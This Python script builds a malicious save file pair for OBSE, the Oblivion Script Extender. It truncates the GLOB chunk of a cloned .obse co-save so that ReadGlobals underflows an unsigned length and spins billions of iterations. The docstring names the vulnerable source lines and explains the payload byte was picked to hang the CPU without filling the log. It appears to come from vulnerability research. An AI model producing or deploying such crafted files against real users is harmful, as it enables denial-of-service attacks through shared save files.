"""Build s17_glob.{ess,obse}: clone s3_poison.obse + weye.ess with a truncated 4-byte GLOB chunk (00 00 00 00).

ReadGlobals (src/OBSE/InternalSerialization.cpp:117-148) underflows UInt32 dataLen (3 - 8 = 0xFFFFFFFB)
and spins ~3.82B iterations (using byte 0x00, NOT 0x02, so it hangs CPU without flooding obse.log).

Usage: build_s17_obse.py <src_obse> <src_ess> <out_dir>
"""
import shutil
import struct
import sys
from pathlib import Path


def main() -> None:
    src_obse = Path(sys.argv[1])
    src_ess = Path(sys.argv[2])
    out_dir = Path(sys.argv[3])
    out_dir.mkdir(parents=True, exist_ok=True)

    b = bytearray(src_obse.read_bytes())
    sig, fmt, ov_maj, ov_min, obl_ver, nplug = struct.unpack_from("<4sIHHII", b, 0)
    assert sig == b"OBSE" and nplug >= 1
    op, nch, plen = struct.unpack_from("<III", b, 20)
    off = 32
    new_chunks = bytearray()
    found_glob = False
    for _ in range(nch):
        ct, cv, cl = struct.unpack_from("<4sII", b, off)
        payload = bytes(b[off + 12 : off + 12 + cl])
        off += 12 + cl
        if ct == b"BOLG":  # 'GLOB' little-endian
            payload = b"\x00\x00\x00\x00"
            cv = 1
            found_glob = True
        new_chunks += struct.pack("<4sII", ct, cv, len(payload)) + payload
    assert found_glob, "GLOB chunk not found in source .obse"

    out_obse = out_dir / "s17_glob.obse"
    out_ess = out_dir / "s17_glob.ess"
    hdr = bytes(b[:20]) + struct.pack("<III", op, nch, len(new_chunks))
    out_obse.write_bytes(hdr + bytes(new_chunks) + bytes(b[off:]))
    shutil.copy2(src_ess, out_ess)
    print(f"wrote {out_obse} ({out_obse.stat().st_size} B) + {out_ess} ({out_ess.stat().st_size} B)")


if __name__ == "__main__":
    main()
